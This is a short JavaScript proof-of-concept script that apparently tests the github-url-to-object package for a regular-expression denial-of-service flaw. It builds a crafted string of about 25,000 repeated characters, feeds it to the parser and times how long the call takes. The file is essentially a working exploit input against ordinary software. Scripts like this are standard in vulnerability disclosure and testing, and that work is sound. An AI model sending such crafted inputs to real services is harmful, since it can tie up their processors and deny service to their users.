const gh = require("github-url-to-object");

const attackString = "a/a" + "a".repeat(25000) + "a/";

console.time("github-url-to-object");

const result = gh(attackString);

console.timeEnd("github-url-to-object");

console.log("Result:", result);